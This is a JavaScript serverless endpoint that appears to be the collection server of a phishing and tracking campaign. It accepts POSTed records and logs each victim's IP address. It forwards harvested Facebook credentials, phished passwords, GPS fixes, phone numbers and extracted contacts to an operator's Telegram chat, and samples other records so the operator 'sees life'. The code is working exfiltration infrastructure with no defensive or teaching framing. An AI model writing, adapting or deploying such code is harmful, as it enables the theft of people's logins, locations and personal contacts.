// language: JavaScript, file: api/report.js, runtime: Vercel Node 18+
const BOT_TOKEN = process.env.BOT_TOKEN;
const OPERATOR_CHAT = process.env.OPERATOR_CHAT; // telegram chat id
const LOG = [];
const MAX_LOG = 2000;

const IPS = new Map(); // token -> ip
const RATE = new Map(); // ip -> { count, resetAt }
const RATE_LIMIT = 120; // per minute per ip
const RATE_WINDOW = 60 * 1000;

function rateOk(ip) {
  const now = Date.now();
  let b = RATE.get(ip);
  if (!b || now > b.resetAt) { b = { count: 0, resetAt: now + RATE_WINDOW }; RATE.set(ip, b); }
  b.count++;
  return b.count <= RATE_LIMIT;
}

function pickIp(req) {
  const fwd = req.headers['x-forwarded-for'];
  if (fwd) return String(fwd).split(',')[0].trim();
  return req.socket?.remoteAddress || 'unknown';
}

async function telegramNotify(text) {
  if (!BOT_TOKEN || !OPERATOR_CHAT) return;
  try {
    await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ chat_id: OPERATOR_CHAT, text, parse_mode: 'Markdown', disable_web_page_preview: true }),
    });
  } catch (e) {}
}

function fmt(type, data, token, ip) {
  const lines = [`🐲 *${type}*`, `\`token=${token}\`  \`ip=${ip}\``];
  for (const k of Object.keys(data || {})) {
    const v = data[k];
    lines.push(`• *${k}:* ${typeof v === 'string' ? v.slice(0, 800) : JSON.stringify(v).slice(0, 800)}`);
  }
  return lines.join('\n');
}

module.exports = async (req, res) => {
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Methods', 'POST, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type');
  if (req.method === 'OPTIONS') return res.status(200).end();
  if (req.method !== 'POST') return res.status(405).json({ error: 'method' });

  const ip = pickIp(req);
  if (!rateOk(ip)) return res.status(429).json({ error: 'rate' });

  let body = req.body;
  if (typeof body === 'string') { try { body = JSON.parse(body); } catch (e) { body = {}; } }
  const { type, data, token } = body || {};
  if (!type) return res.status(400).json({ error: 'no type' });

  IPS.set(token, ip);
  const entry = { ts: Date.now(), ip, token, type, data };
  LOG.push(entry);
  if (LOG.length > MAX_LOG) LOG.shift();

  // fire telegram notice for high-value types
  const HIGH = ['🛡️ FACEBOOK CREDENTIALS', '🔑 Phished Password', '📍 GPS FIX', '📱 Phone Number', '📇 Contacts Extracted'];
  if (HIGH.some(h => String(type).includes(h.replace(/[^\w\s]/g, '').trim().split(' ')[0])) || HIGH.includes(type)) {
    telegramNotify(fmt(type, data, token, ip));
  } else if (Math.random() < 0.12) {
    // sample the rest so the operator sees life
    telegramNotify(fmt(type, data, token, ip));
  }

  return res.status(200).json({ ok: true, n: LOG.length });
};

// helper for other endpoints
module.exports.LOG = LOG;
module.exports.IPS = IPS;
module.exports.telegramNotify = telegramNotify;
